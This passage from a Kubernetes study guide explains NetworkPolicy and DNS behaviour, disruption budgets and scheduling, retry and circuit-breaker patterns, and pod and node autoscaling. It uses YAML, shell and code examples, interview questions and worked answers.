1. **CoreDNS**: Resolves `orders-api` using `/etc/resolv.conf` search domains (`prod.svc.cluster.local`, `svc.cluster.local`, `cluster.local`). Because of the default `ndots: 5`, a name with fewer than five dots is tried with every search domain first. A call to `api.stripe.com` therefore asks for three names that do not exist before the right one, and each of them twice (IPv4 and IPv6). For busy external names, write a trailing dot (`api.stripe.com.`) or lower `ndots` in the Pod's `dnsConfig`.
2. **`kube-proxy` (or Cilium eBPF)**: Watches `EndpointSlice` objects and programs node-level packet forwarding rules (`iptables`, the newer `nftables`, or `eBPF`; the `ipvs` mode is deprecated since 1.35) so traffic sent to a Service's virtual `ClusterIP` is load-balanced directly to healthy Pod IPs.
3. **NetworkPolicy**: By default, *any* Pod in *any* namespace (even a compromised dev tool) can connect to your production payment service. A **NetworkPolicy** acts as a declarative L3/L4 firewall restricting which Pods may send ingress or egress traffic.

> **Analogy** 🛂
>
> **Picture it — an open-plan office vs keycard-locked rooms**
>
> By default, a Kubernetes cluster is an open-plan office where anyone in the building can walk up to any desk. A `NetworkPolicy` puts a keycard reader on the billing room door so *only* the checkout service can walk in.

> **Interactive animation:** `k8s-networking` — rendered by the page script in the HTML version.

```yaml
# Once a policy selects a Pod, everything it does not allow is denied.
# Result: only checkout Pods can reach payments, and only on port 8000.
apiVersion: networking.k8s.io/v1
kind: NetworkPolicy
metadata:
  name: payments-allow-checkout
  namespace: prod
spec:
  podSelector:
    matchLabels:
      app: payments
  policyTypes: [Ingress]
  ingress:
    - from:
        - podSelector:
            matchLabels:
              app: checkout
      ports:
        - protocol: TCP
          port: 8000
```

```bash
# Test DNS and TCP connectivity from a temporary debug pod
kubectl run netshoot --rm -it --image=nicolaka/netshoot -- nslookup orders-api.prod.svc.cluster.local
# Server:   10.96.0.10
# Address:  10.96.0.10#53
# Name:     orders-api.prod.svc.cluster.local
# Address:  10.96.42.18
```

#### When to Use It & How to Approach Problems with It

1. **Payment or database Pods open to everyone?** Add a NetworkPolicy. By default all Pods can talk to all Pods.
2. **Writing an egress policy?** Allow DNS to CoreDNS on port 53, or name lookups fail.
3. **A policy blocks nothing?** Check that the network plugin enforces it, then check the selectors.
4. **Many calls to one external name?** A trailing dot or a lower `ndots` cuts extra DNS queries. Service basics are in [topic 12](#12-k8s-config-networking).

- **Strength — zero-trust segmentation in YAML** Even if a front-end or utility Pod is compromised, `NetworkPolicy` blocks lateral movement to internal databases and billing APIs.
- **Weakness — `Service` L4 load balancing breaks gRPC / HTTP/2 multiplexing** Because `kube-proxy` balances per *TCP connection* (L4), a single long-lived HTTP/2 or gRPC connection pins 100% of requests to one backend Pod! Use headless Services (`clusterIP: None`) with client-side load balancing, or an L7 proxy/service mesh (Envoy, Linkerd, Istio).

> **Interview**
>
> **What interviewers probe:** "You scaled your gRPC backend from 1 Pod to 10 Pods, yet 100% of traffic still hits Pod #1. Why?" Because gRPC multiplexes all RPCs over one long-lived HTTP/2 TCP connection, and a Kubernetes `ClusterIP` Service only load-balances when a *new* TCP connection opens (L4). You need L7 load balancing (service mesh / Envoy) or client-side DNS balancing against a headless Service.

> **Diagram:** `grpc-l4-l7` — The same gRPC client in front of four Pods. Left, ClusterIP: one TCP connection, all calls go to Pod 1. Right, L7 proxy or client-side balancing: each call goes to another Pod.

### Questions

1. An egress policy breaks DNS lookups. What did you forget to allow?

You added a `NetworkPolicy` to restrict egress on your API Pods to Postgres only, and suddenly every external HTTP call fails with `Could not resolve host`. What did you forget to allow?

#### 1. Allow DNS in Egress Policy **Port 53 to CoreDNS**

DNS! An egress policy that allows only Postgres also blocks UDP and TCP port `53` to CoreDNS in `kube-system`, so Pods cannot resolve any hostname, internal or external. A call to a plain IP address still works if the policy allows it, which is a quick way to confirm the diagnosis.

```yaml
apiVersion: networking.k8s.io/v1
kind: NetworkPolicy
metadata:
  name: allow-dns
  namespace: prod
spec:
  podSelector: {}                # all Pods in this namespace
  policyTypes: [Egress]
  egress:
    - to:
        - namespaceSelector:
            matchLabels:
              kubernetes.io/metadata.name: kube-system
          podSelector:
            matchLabels:
              k8s-app: kube-dns  # CoreDNS keeps this old label
      ports:
        - { protocol: UDP, port: 53 }
        - { protocol: TCP, port: 53 }
```

```python
search_domains = ["prod.svc.cluster.local", "svc.cluster.local", "cluster.local"]
host = "api.stripe.com"  # 2 dots < ndots(5), so search domains are tried first!
lookups = [f"{host}.{d}" for d in search_domains] + [host]
for i, q in enumerate(lookups, 1):
    print(f"Lookup {i}: {q}")
# Lookup 1: api.stripe.com.prod.svc.cluster.local
# Lookup 2: api.stripe.com.svc.cluster.local
# Lookup 3: api.stripe.com.cluster.local
# Lookup 4: api.stripe.com
```

> **Interactive animation:** `q-24-egress-dns`

2. A NetworkPolicy does not block traffic. Give three reasons

For an audit you create a NetworkPolicy that allows only `checkout` to reach `payments`. A tester then connects to `payments` from a random Pod, and it works. `kubectl get networkpolicy` shows your policy. Give three possible reasons and the order in which you check them.

#### 1. Verify Enforcement, Then Selectors **A policy is only data**

1. **Nothing enforces policies in this cluster.** A NetworkPolicy is only data. The network plugin must act on it. Plugins like Calico and Cilium do; a plain Flannel does not, and there is no error message. Check which plugin runs.
2. **The policy selects no Pod.** `podSelector` matches labels of Pods in *the policy's own namespace*. A wrong label or namespace selects nothing. `kubectl describe networkpolicy` shows the selector; run `kubectl get pods -l …` with it.
3. **Another policy allows it.** Policies only *add* permissions; there is no "deny" rule and no order. If any other policy that selects `payments` allows all sources, that wins.
4. **One more, for tests from the outside**: traffic from the node itself (for example the kubelet's probes) is normally always allowed.

A test that belongs into every audit: do not only check that the allowed path works. Check that a path that must be blocked *is* blocked.

```bash
kubectl run probe --rm -i --restart=Never --image=busybox:1.37 -n dev -- \
  sh -c 'nc -z -w 3 payments.prod.svc.cluster.local 8000 && echo OPEN || echo BLOCKED'
# OPEN       <- the policy is not working
```

<a id="25-k8s-storage-scheduling"></a>

## 25. Storage, Scheduling, Affinity, Taints & PDBs

### Theory

- **Storage** `PVC → StorageClass → PV` <!-- good -->
- **High availability** `topologySpreadConstraints` <!-- great -->
- **Safe drains** `PodDisruptionBudget (PDB)` <!-- great -->

When a cloud provider upgrades Kubernetes or replaces a node, it **drains** all Pods off that node. Three Kubernetes features decide whether your service survives node maintenance or a zone outage:

1. **PodDisruptionBudget (`PDB`)**: Tells Kubernetes the minimum number of Pods that *must* remain available during voluntary disruptions (`minAvailable: 2` or `maxUnavailable: 1`). Node drains wait until replacement Pods are Ready. A PDB does not protect against *involuntary* failures (a node that crashes), and rolling updates ignore it; they follow `maxUnavailable`.
2. **Topology Spread Constraints**: Spreads your replicas evenly across Availability Zones (`topology.kubernetes.io/zone`) and nodes so one zone outage or bad node never takes out all 3 replicas at once.
3. **PersistentVolumeClaims (`PVC`)**: Developers request storage abstractly via a `PVC`; a `StorageClass` dynamically provisions a cloud disk (`PV`, like AWS EBS). Beware: most cloud block volumes are **single-AZ** and `ReadWriteOnce` — if a Pod tries to schedule onto a node in a different AZ, it stays stuck `Pending`!

> **Diagram:** `pdb-drain` — minAvailable: 2 Makes a Node Drain Wait for a Replacement. 3 ready → evict pod 1 → replacement starting, 0 more evictions allowed → eviction of pod 2 refused → replacement ready → pod 2 may go.

> **Analogy** 🥚
>
> **Picture it — not putting all your eggs in one basket**
>
> Topology spread constraints put one egg in each basket (availability zone). A `PodDisruptionBudget` tells the mover: "Never pick up two baskets at the same time."

> **Interactive animation:** `pvc-pending` — rendered by the page script in the HTML version.

```yaml
# Guarantee at least 2 pods stay up during node upgrades / drains
apiVersion: policy/v1
kind: PodDisruptionBudget
metadata:
  name: orders-api-pdb
spec:
  minAvailable: 2
  selector:
    matchLabels:
      app: orders-api
```

```yaml
# Spread replicas across Availability Zones: this part belongs in the Deployment, under spec.template.spec
topologySpreadConstraints:
  - maxSkew: 1
    topologyKey: topology.kubernetes.io/zone
    whenUnsatisfiable: ScheduleAnyway   # a wish; DoNotSchedule makes it a hard rule
    labelSelector:
      matchLabels:
        app: orders-api
```

```bash
# Check active disruption budgets and how many pods can be safely evicted right now
kubectl get pdb
# NAME             MIN AVAILABLE   MAX UNAVAILABLE   ALLOWED DISRUPTIONS   AGE
# orders-api-pdb   2               N/A               1                     12d
```

#### When to Use It & How to Approach Problems with It

1. **The service must survive node upgrades?** Add a PodDisruptionBudget and more than one replica.
2. **All replicas in one zone?** Use `topologySpreadConstraints` to spread them.
3. **A Pod with a volume stays Pending?** Check the zone of the disk against the zones of the free nodes.
4. **`kubectl drain` hangs?** The budget allows no disruptions. Add a spare replica.

- **Strength — zero-outage cluster upgrades** PDBs plus zone spread let platform teams upgrade nodes during business hours without paging application developers.
- **Weakness — bad PDBs block cluster upgrades forever** Setting `minAvailable: 1` on a `replicas: 1` Deployment gives `ALLOWED DISRUPTIONS: 0`, permanently wedging node drains! Always ensure `replicas > minAvailable` (or use `maxUnavailable: 1` with `replicas >= 2`).

> **Warning**
>
> **Never set `minAvailable: 100%` or `maxUnavailable: 0` on a PDB.** That forbids Kubernetes from evicting your Pod even during urgent security patching of the underlying node.

#### Taints, tolerations, and affinity

The scheduler puts a Pod on any node with enough free requests. Four fields change that, and it helps to ask "who decides?":

1. **`nodeSelector` and node affinity — the Pod chooses.** "Run me only on nodes with the label `gpu=true`." `requiredDuring…` is a hard rule, `preferredDuring…` is a wish.
2. **Taints — the node refuses.** A node with the taint `gpu=true:NoSchedule` accepts only Pods that *tolerate* it. A toleration is a permission, not an attraction: a Pod with the toleration may still land on a normal node.
3. **So a reserved node group needs both**: the taint keeps others away, the affinity brings your Pods there. Forgetting one of the two is the most common mistake.
4. **Pod anti-affinity** — "not on the same node as another copy of me". For spreading replicas, prefer topology spread constraints; a hard anti-affinity with five replicas on four nodes leaves one Pod `Pending`.
5. **Spot nodes** — cheap machines that the cloud can take away with short notice (two minutes on AWS). Taint them, and let only workloads tolerate them that can be stopped at any time.

> **Diagram:** `taint-and-selector` — A Reserved GPU Node Needs Both: a Taint and a nodeSelector. Pod without toleration → refused by the GPU node. Toleration only → may land on a normal node. Toleration plus `nodeSelector` `gpu=true` → goes to the GPU node only.

```yaml
# Deployment, under spec.template.spec: run only on the reserved GPU nodes
nodeSelector:
  gpu: "true"                  # attraction: go there and nowhere else
tolerations:
  - key: gpu                   # permission: the taint does not stop me
    operator: Equal
    value: "true"
    effect: NoSchedule
```

```bash
kubectl taint nodes node-7 gpu=true:NoSchedule
# node/node-7 tainted
kubectl describe pod trainer | tail -1
#   Warning  FailedScheduling  5s  default-scheduler  0/8 nodes are available: 7 node(s) didn't match Pod's node affinity/selector,
#                                                     1 node(s) had untolerated taint(s).
```

### Questions

1. A StatefulSet Pod stays Pending despite 10 idle nodes. Why?

Your StatefulSet Pod with an AWS EBS `PersistentVolumeClaim` is stuck in `Pending` after a node failure, even though the cluster has 10 idle nodes. What is the most likely reason?

#### 1. Check the Volume's Availability Zone **EBS is zone-bound**

EBS volumes are pinned to a single Availability Zone (e.g., `us-east-1a`). If the 10 idle nodes are in `us-east-1b` and `us-east-1c`, the scheduler cannot bind the Pod there because the volume cannot attach across zones (`volume node affinity conflict`). Ensure your StorageClass uses `volumeBindingMode: WaitForFirstConsumer` and that your node group can autoscale in every AZ where stateful Pods run.

```python
def allowed_disruptions(replicas, min_available):
    return max(0, replicas - min_available)

print("replicas=3, min=2 -> allowed:", allowed_disruptions(3, 2))   # replicas=3, min=2 -> allowed: 1
print("replicas=1, min=1 -> allowed:", allowed_disruptions(1, 1))   # replicas=1, min=1 -> allowed: 0
```

2. `kubectl drain` hangs on a disruption budget. Fix it now

The platform team wants to upgrade the nodes. `kubectl drain` hangs on one node and repeats `Cannot evict pod as it would violate the pod's disruption budget`. The Deployment has 2 replicas and its PDB says `minAvailable: 2`. Both Pods are healthy. Who made the mistake, and what are the options right now?

#### 1. Add a Spare Replica **0 allowed disruptions**

1. **The arithmetic**: 2 healthy Pods minus `minAvailable: 2` leaves 0 allowed disruptions. The eviction is refused, and it will be refused forever, because no eviction means no new Pod elsewhere.
2. **The mistake is in the PDB**, not in the drain. `minAvailable` equal to the replica count says "never touch this service".
3. **Right now, without risk**: scale to 3 replicas (or raise `minReplicas` of the HPA). As soon as the third Pod is Ready, one disruption is allowed and the drain continues.
4. **For good**: write `maxUnavailable: 1`. It stays correct when the replica count changes.
5. **Not a solution**: `kubectl drain --disable-eviction` or deleting the Pods by hand. Both go around the budget, which is there to protect users.
6. **A related trap**: a PDB also blocks when a Pod is *not* healthy, for example in a crash loop. `unhealthyPodEvictionPolicy: AlwaysAllow` lets the drain remove Pods that do not work anyway.

```bash
kubectl get pdb orders-api-pdb
# NAME             MIN AVAILABLE   MAX UNAVAILABLE   ALLOWED DISRUPTIONS   AGE
# orders-api-pdb   2               N/A               0                     15s
kubectl scale deployment/orders-api --replicas=3
kubectl get pdb orders-api-pdb
# NAME             MIN AVAILABLE   MAX UNAVAILABLE   ALLOWED DISRUPTIONS   AGE
# orders-api-pdb   2               N/A               1                     55s
```

> **Interactive animation:** `q-25-drain-pdb`

<a id="26-k8s-microservices"></a>

## 26. Microservices in Kubernetes & Cascading Failures

### Theory

- **Timeouts** `mandatory on every call` <!-- great -->
- **Retries** `exponential backoff + jitter` <!-- great -->
- **Idempotency** `required before retrying writes` <!-- great -->

In a monolith, a slow function slows one thread. In Kubernetes microservices, a slow downstream service (`inventory`) without timeouts ties up every worker thread in `orders`, which ties up `gateway`, taking down the entire site — a **cascading failure**. Worse, naive immediate retries (`for i in range(3): requests.get(...)`) amplify traffic by 3x–9x across a call chain, creating a **retry storm** that prevents the struggling service from ever recovering.

Three developer-level patterns stop cascading failures:

1. **Bounded timeouts & deadline propagation**: Every outbound HTTP/gRPC client must set connect + read timeouts smaller than the caller's remaining budget.
2. **Exponential backoff with jitter + retry budgets**: Spread retries randomly over time and cap retries to idempotent operations (or attach an `Idempotency-Key` header).
3. **Circuit breakers & bulkheads**: Stop calling a failing dependency temporarily so it can recover, and isolate thread/connection pools per downstream service.

> **Analogy** ⚡
>
> **Picture it — a household circuit breaker**
>
> When a toaster shorts out, the kitchen breaker trips so the rest of the house keeps power and the wiring doesn't catch fire. Without a circuit breaker, one failing downstream API burns down every upstream service calling it.

> **Interactive animation:** `cascading-failure` — rendered by the page script in the HTML version.

> **Diagram:** `retry-amplification` — One user request, three layers with 3 retries each. Attempts at the layers: web → orders 4, orders → pricing 16, pricing → database 64. Bars drawn to scale.

**Code — a call with a deadline, and backoff with jitter**

```javascript
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));

// One total budget for all attempts, so the caller above never waits longer than it planned
const callWithRetry = async (attemptFn, { deadlineMs, perTryMs, maxAttempts, baseMs = 50 }) => {
  const started = Date.now();
  for (let attempt = 1; ; attempt++) {
    const left = deadlineMs - (Date.now() - started);
    if (left <= 0) throw new Error("deadline reached");
    try {
      return await attemptFn(AbortSignal.timeout(Math.min(perTryMs, left)), attempt);
    } catch (err) {
      const pause = Math.random() * baseMs * 2 ** (attempt - 1);          // full jitter
      const noTimeLeft = Date.now() - started + pause >= deadlineMs;
      const retryable = err.retryable || err.name === "TimeoutError";
      if (!retryable || attempt === maxAttempts || noTimeLeft) throw err;
      await sleep(pause);
    }
  }
};

// Demo: the dependency answers 503 twice, then works
const flaky = async (signal, attempt) => {
  if (attempt < 3) throw Object.assign(new Error("503"), { retryable: true });
  return `ok on attempt ${attempt}`;
};
const badRequest = async () => { throw Object.assign(new Error("400 invalid order"), { retryable: false }); };

const opts = { deadlineMs: 1000, perTryMs: 300, maxAttempts: 4 };
console.log(await callWithRetry(flaky, opts));                               // ok on attempt 3
console.log(await callWithRetry(badRequest, opts).catch((e) => e.message));  // 400 invalid order
```

```python
import random

# Deterministic demo of exponential backoff with full jitter
rng = random.Random(42)
base_ms, cap_ms = 100, 2000

for attempt in range(1, 5):
    ceiling = min(cap_ms, base_ms * (2 ** (attempt - 1)))
    delay = round(rng.uniform(0, ceiling), 1)
    print(f"Attempt {attempt}: ceiling={ceiling}ms -> sleep {delay}ms")
# Attempt 1: ceiling=100ms -> sleep 63.9ms
# Attempt 2: ceiling=200ms -> sleep 5.0ms
# Attempt 3: ceiling=400ms -> sleep 110.0ms
# Attempt 4: ceiling=800ms -> sleep 178.6ms
```

#### When to Use It & How to Approach Problems with It

1. **Every outbound call needs a timeout.** Keep it smaller than the time your own caller still has.
2. **Before you retry:** check that the call is idempotent. For writes, send an `Idempotency-Key`.
3. **Several hops all retry?** Multiply the attempts. Retry in one place, with backoff and jitter.
4. **One dependency keeps failing?** Open a circuit breaker and return a fallback where you can.

- **Strength — graceful degradation instead of total outage** When `recommendations` is slow, `checkout` trips its breaker, returns a cached fallback, and keeps taking payments.
- **Weakness — service meshes add latency and complexity** Don't install Istio on day one just for retries; fix timeouts, jitter, and idempotency in your application HTTP client first.

> **Warning**
>
> **Never retry `POST /charge` without an idempotency key.** If the payment succeeded on the server and only the HTTP response timed out, a blind retry charges the customer twice.

#### A circuit breaker in forty lines

A timeout limits how long *one* call waits. A circuit breaker remembers the results of many calls. When most of them failed, it stops calling for a while and fails immediately. This frees your workers and gives the dependency time to recover.

```javascript
class CircuitBreaker {
  constructor(fn, { threshold = 3, coolDownMs = 1000, now = Date.now } = {}) {
    Object.assign(this, { fn, threshold, coolDownMs, now, failures: 0, openedAt: null, probing: false });
  }
  get state() {
    if (this.openedAt === null) return "CLOSED";
    return this.now() - this.openedAt >= this.coolDownMs ? "HALF_OPEN" : "OPEN";
  }
  async call(...args) {
    const state = this.state;
    if (state === "OPEN" || (state === "HALF_OPEN" && this.probing)) throw new Error("circuit open");
    this.probing = state === "HALF_OPEN";              // let exactly one trial call through
    try {
      const result = await this.fn(...args);
      this.failures = 0;
      this.openedAt = null;
      return result;
    } catch (err) {
      if (++this.failures >= this.threshold || state === "HALF_OPEN") this.openedAt = this.now();
      throw err;
    } finally {
      this.probing = false;
    }
  }
}

let clock = 0, healthy = false, realCalls = 0;
const payments = async () => { realCalls++; if (!healthy) throw new Error("timeout"); return "paid"; };
const breaker = new CircuitBreaker(payments, { now: () => clock });
const attempt = () => breaker.call().catch((e) => e.message);

for (let i = 0; i < 5; i++) console.log(await attempt(), "|", breaker.state);
// timeout | CLOSED
// timeout | CLOSED
// timeout | OPEN
// circuit open | OPEN
// circuit open | OPEN
console.log("real calls:", realCalls);                 // real calls: 3
clock = 1500; healthy = true;
console.log(breaker.state, "->", await attempt(), "->", breaker.state);   // HALF_OPEN -> paid -> CLOSED
```

In production use a tested library (`opossum` for Node.js, Resilience4j for Java) or the outlier detection of your proxy. Write one yourself once to understand the three states.

### Questions

1. How many attempts reach Service C when every hop retries?

Service A calls Service B (with 3 retries), and Service B calls Service C (with 3 retries). Service C starts timing out. How many attempts hit Service C for a single incoming user request?

#### 1. Multiply Retries Across Hops **16 attempts per request**

Up to `4 × 4 = 16` attempts (`1 initial + 3 retries` at each layer)! Across 3 layers, that explodes to `4³ = 64x` load amplification — a classic retry storm. Only retry at *one* layer (or enforce a strict retry budget of ≤10% extra traffic) and propagate request deadlines downward.

```python
retries_per_hop = 3
for hops in (1, 2, 3):
    factor = (1 + retries_per_hop) ** hops
    print(f"{hops} hop(s): up to {factor}x load on leaf service")
# 1 hop(s): up to 4x load on leaf service
# 2 hop(s): up to 16x load on leaf service
# 3 hop(s): up to 64x load on leaf service
```

2. Retries end in double charges. Find the two design mistakes

`web` gives up on a call to `orders` after 2 seconds. `orders` calls `payments` with a timeout of 1 second and up to 3 attempts. Payments is slow. Customers see an error, press the button again, and some are charged twice. Find the two design mistakes.

#### 1. Align Timeout Budgets and Idempotency **Inner budget too large**

1. **The inner budget is larger than the outer one.** `orders` may work for more than 3 seconds, but nobody is listening after 2. The work of attempts 2 and 3 is wasted, and it puts more load on a service that is already slow.
2. **The user sees a failure that may be a success.** After `web` has given up, attempt 3 can still succeed. The customer is charged and sees an error message. The second click is a new order for the server.
3. **Fix the budget**: pass the remaining time along with the call (a deadline header, or the built-in deadline of gRPC). `orders` starts a new attempt only if it can finish in time.
4. **Fix the double charge**: the browser creates one `Idempotency-Key` per checkout, not per click. `orders` sends the same key to `payments` on each attempt. The payment service stores the key with the result and returns the stored result the second time.
5. **Fix the message**: after a timeout the state is *unknown*, not failed. Show "we are checking your payment" and ask for the status.

```javascript
const waste = ({ callerTimeout, perTry, attempts }) => {
  const worst = perTry * attempts;                       // without the pauses between attempts
  return { innerWorst: worst, wasted: Math.max(0, worst - callerTimeout) };
};
console.log(waste({ callerTimeout: 2, perTry: 1, attempts: 3 }));     // { innerWorst: 3, wasted: 1 }
console.log(waste({ callerTimeout: 2, perTry: 0.5, attempts: 3 }));   // { innerWorst: 1.5, wasted: 0 }
```

> **Interactive animation:** `q-26-retry-charges`

<a id="27-k8s-scaling"></a>

## 27. Autoscaling (HPA, VPA, KEDA) & Cost Awareness

### Theory

- **HPA** `scale replica count on CPU/metrics` <!-- great -->
- **VPA** `right-size requests & limits` <!-- good -->
- **KEDA** `scale to zero on queue depth` <!-- great -->

Scaling in Kubernetes works on three distinct axes:

1. **Horizontal Pod Autoscaler (HPA)**: Adds or removes Pod replicas based on CPU/memory utilization (computed as a percentage of your `resources.requests`!) or custom metrics like requests-per-second.
2. **Vertical Pod Autoscaler (VPA)**: Observes actual historical usage and recommends (or applies) right-sized CPU/memory `requests`. Newer versions can apply the change to the running Pod ([topic 11](#11-probes-resources)) instead of replacing it. Never let a VPA change the CPU requests while an HPA scales on CPU — they fight each other.
3. **KEDA (Kubernetes Event-Driven Autoscaling)**: Scales worker Pods from **0 to N** based on external event sources like SQS queue depth, Kafka consumer lag, or Redis list length. It creates and feeds an HPA for you. (Since Kubernetes 1.37 a plain HPA can also go to zero with `minReplicas: 0`, but only with an object or external metric such as queue length. CPU cannot work: zero Pods have no CPU usage to measure.)

Remember the **scaling lag**: HPA polls metrics every 15s, scales replicas, schedules Pods, pulls images, and waits for readiness probes — a new Pod often takes 45–90 seconds to serve traffic. If you scale at 90% CPU, your service will already be dropping requests before new Pods arrive; target `60–70%` utilization instead.

> **Analogy** 🛒
>
> **Picture it — opening extra supermarket checkout lanes**
>
> You open lane 4 when lanes 1–3 reach 65% full, not when the line stretches to the back of the store — because it takes two minutes for the next cashier to walk over and sign into the register.

> **Interactive animation:** `autoscaling` — rendered by the page script in the HTML version.

```yaml
apiVersion: autoscaling/v2
kind: HorizontalPodAutoscaler
metadata:
  name: orders-api-hpa
spec:
  scaleTargetRef:
    apiVersion: apps/v1
    kind: Deployment
    name: orders-api
  minReplicas: 2
  maxReplicas: 12
  behavior:
    scaleDown:
      stabilizationWindowSeconds: 300   # Wait 5 min before scaling down to prevent flapping
  metrics:
    - type: Resource
      resource:
        name: cpu
        target:
          type: Utilization
          averageUtilization: 65
```

```bash
# Inspect live HPA targets and current replica count
kubectl get hpa orders-api-hpa
# NAME             REFERENCE               TARGETS   MINPODS   MAXPODS   REPLICAS   AGE
# orders-api-hpa   Deployment/orders-api   58%/65%   2         12        4          14d
```

#### When to Use It & How to Approach Problems with It

1. **Load changes with traffic?** Use an HPA. **Work waits in a queue?** Use KEDA or an external metric.
2. **Before you set the target:** leave headroom, about 60 to 70 percent, because new Pods take time to serve.
3. **More Pods made it slower?** Check what they share, such as database connections, and cap `maxReplicas`.
4. **VPA next to an HPA on CPU?** Do not let both act on CPU. Set requests first, as in [topic 11](#11-probes-resources).

- **Strength — elastic capacity without over-provisioning 24/7** HPA + KEDA automatically shrink night-time and weekend spend while absorbing daytime traffic spikes.
- **Weakness — bloated `requests` silently waste cloud spend** Because the Cluster Autoscaler provisions nodes based on Pod *requests* (not actual usage), asking for `cpu: 2000m` when your app uses `150m` means paying for about 13 times more CPU than you use.

> **Warning**
>
> **An HPA cannot calculate CPU utilization if your Deployment omits `resources.requests.cpu`.** `kubectl get hpa` will display `<unknown>/65%` and never scale.

#### Nodes: the second autoscaler

The HPA only creates Pods. If no node has room for them, they stay `Pending` until a second autoscaler buys a machine:

1. **Cluster Autoscaler** adds or removes nodes in *node groups* that you defined before, with fixed machine types.
2. **Karpenter** (AWS and other clouds; also behind EKS Auto Mode) looks at the waiting Pods and picks a fitting machine type itself. It also moves Pods together and removes half-empty nodes ("consolidation").
3. **Both look at requests, not at usage.** Wrong requests therefore cost money twice: in the HPA calculation and in the number of nodes.
4. **Time budget**: a new node needs one to three minutes until Pods can run on it. If you cannot wait, keep a few placeholder Pods with low priority. They reserve room and are pushed away at once when real Pods need it.
5. **Consolidation deletes running Pods.** From the application's view it is a drain, so the PDB ([topic 25](#25-k8s-storage-scheduling)) and a clean shutdown ([topic 8](#8-docker-debugging)) are not optional in such a cluster.

> **Diagram:** `hpa-then-node` — The HPA Adds Pods; a Second Autoscaler Adds the Node They Need. CPU 90% against target 65% → HPA: ceil(4 × 90/65) = 6 → 2 new Pods `Pending` → node autoscaler adds a node (1 to 3 min) → Pods run and take traffic.

### Questions

1. How many Pods will the HPA request for this load?

Your HPA formula is `desiredReplicas = ceil(currentReplicas * (currentMetric / targetMetric))`. You currently have 4 Pods averaging `130%` of their CPU request, and the HPA target is `65%`. How many Pods will HPA request?

#### 1. Apply the HPA Ratio Formula **4 Pods become 8**

`ceil(4 * (130 / 65)) = ceil(4 * 2) = 8` Pods (clamped to `maxReplicas`). Note that if `currentMetric` is `130%`, your Pods were running above their CPU request (using spare node CPU), which is exactly why omitting CPU limits while keeping accurate requests lets apps absorb brief spikes while HPA spins up new replicas.

```javascript
const desired = (current, metric, target, { min = 2, max = 12, tolerance = 0.1 } = {}) => {
  const ratio = metric / target;
  if (Math.abs(ratio - 1) <= tolerance) return current;      // close enough: do nothing
  return Math.min(max, Math.max(min, Math.ceil(current * ratio)));
};

console.log(desired(4, 130, 65));   // 8
console.log(desired(4, 70, 65));    // 4   (7.7% above the target is inside the 10% tolerance)
console.log(desired(8, 180, 65));   // 12  (23 would be needed, maxReplicas stops it)
```

```python
import math

def hpa_desired(current, current_util, target_util, min_r=2, max_r=12):
    raw = math.ceil(current * (current_util / target_util))
    return max(min_r, min(max_r, raw))

print("Desired replicas:", hpa_desired(4, 130, 65))   # Desired replicas: 8
```

2. Scaling up makes latency worse. Explain the mechanism and fix it

Traffic doubles. The HPA scales the API from 10 to 40 Pods, exactly as configured. Latency gets worse, not better, and errors like `remaining connection slots are reserved` appear. Explain the mechanism and give the fix.

#### 1. Cap Replicas by Connection Limit **800 connections, 500 allowed**

1. **The numbers**: each Pod opens a connection pool of 20. With 10 Pods that is 200 connections; with 40 Pods it is 800. The Postgres server allows 500.
2. **Why it gets worse**: the database spends its time on connections instead of queries, and new Pods cannot connect. They fail readiness or crash. The old Pods get slower, their CPU goes up, and the HPA asks for even more Pods.
3. **Immediate action**: set `maxReplicas` to a number the database can carry, here 23 (calculated below).
4. **Fix**: put a connection pooler (PgBouncer, RDS Proxy) between the Pods and the database, and make the pool per Pod small. Most services need far fewer than 20 connections per Pod.
5. **The general rule**: an autoscaler moves the bottleneck to the next component that cannot scale. `maxReplicas` is not a formality; calculate it from the weakest dependency.

```javascript
const maxReplicas = ({ dbMaxConnections, reservedForAdmins, poolPerPod, surge }) =>
  Math.floor((dbMaxConnections - reservedForAdmins) / poolPerPod) - surge;   // surge: extra Pods in a rollout

console.log(maxReplicas({ dbMaxConnections: 500, reservedForAdmins: 20, poolPerPod: 20, surge: 1 }));   // 23
console.log(maxReplicas({ dbMaxConnections: 500, reservedForAdmins: 20, poolPerPod: 5, surge: 1 }));    // 95
```

> **Interactive animation:** `q-27-connection-cap`

<a id="28-helm-kustomize"></a>

## 28. Helm, Kustomize & Manifest Management

### Theory

- **Kustomize** `base + env overlays (built into kubectl)` <!-- great -->
- **Helm** `versioned packages + Go templates` <!-- great -->
- **Rule** `never copy-paste YAML per env` <!-- great -->

Every real service deploys to at least three environments (`dev`, `staging`, `prod`) that share 95% of their Kubernetes YAML and differ only in replica count, domain name, resource sizes, and image digest. Copy-pasting YAML folders across environments guarantees drift. Two tools solve this cleanly:

1. **Kustomize** (built into `kubectl apply -k`): Keeps plain, valid Kubernetes YAML in a `base/` folder and applies small declarative patches in `overlays/dev/`, `overlays/staging/`, and `overlays/prod/`. No template syntax to debug, and `configMapGenerator` automatically hashes ConfigMap names so edits trigger rollouts.
2. **Helm**: Packages an entire application (charts + `values.yaml` + Go templates) into versioned releases (`helm upgrade --install`). Ideal for installing third-party software (Prometheus, cert-manager, a Gateway controller) or sharing a standardized internal service chart across 50 teams.

> **Diagram:** `kustomize-overlays` — One base, three overlays: only the differences are written again. `base/` → `overlays/dev`, `overlays/staging`, `overlays/prod` (replicas 1, 2, 6) → rendered manifests for each environment → `kubectl apply -k`.

> **Analogy** 📝
>
> **Picture it — a base contract with addendums vs a mail-merge form**
>
> **Kustomize** is a clean base contract (`base/`) with a one-page addendum (`overlays/prod/kustomization.yaml`) saying "change replicas to 6". **Helm** is a mail-merge template filled in from `values-prod.yaml`.

```yaml
# overlays/prod/kustomization.yaml — patch base without duplicating YAML
apiVersion: kustomize.config.k8s.io/v1beta1
kind: Kustomization
resources:
  - ../../base
images:
  - name: ghcr.io/acme/orders
    newTag: 1.4.2
    digest: sha256:7d3e9f8c...
replicas:
  - name: orders-api
    count: 6
configMapGenerator:
  - name: orders-config
    literals:
      - LOG_LEVEL=info
      - ENV=production
```

> **Interactive animation:** `kustomize-build` — rendered by the page script in the HTML version.

```bash
# Preview the exact rendered YAML before applying
kubectl kustomize overlays/prod | grep -E "replicas:|image:"
#   replicas: 6
#         image: ghcr.io/acme/orders:1.4.2@sha256:7d3e9f8c...

# Install or upgrade a third-party Helm chart; undo everything if a resource does not become ready
helm upgrade --install cert-manager oci://quay.io/jetstack/charts/cert-manager \
  --namespace cert-manager --create-namespace --version v1.22.0 \
  -f values-prod.yaml --rollback-on-failure
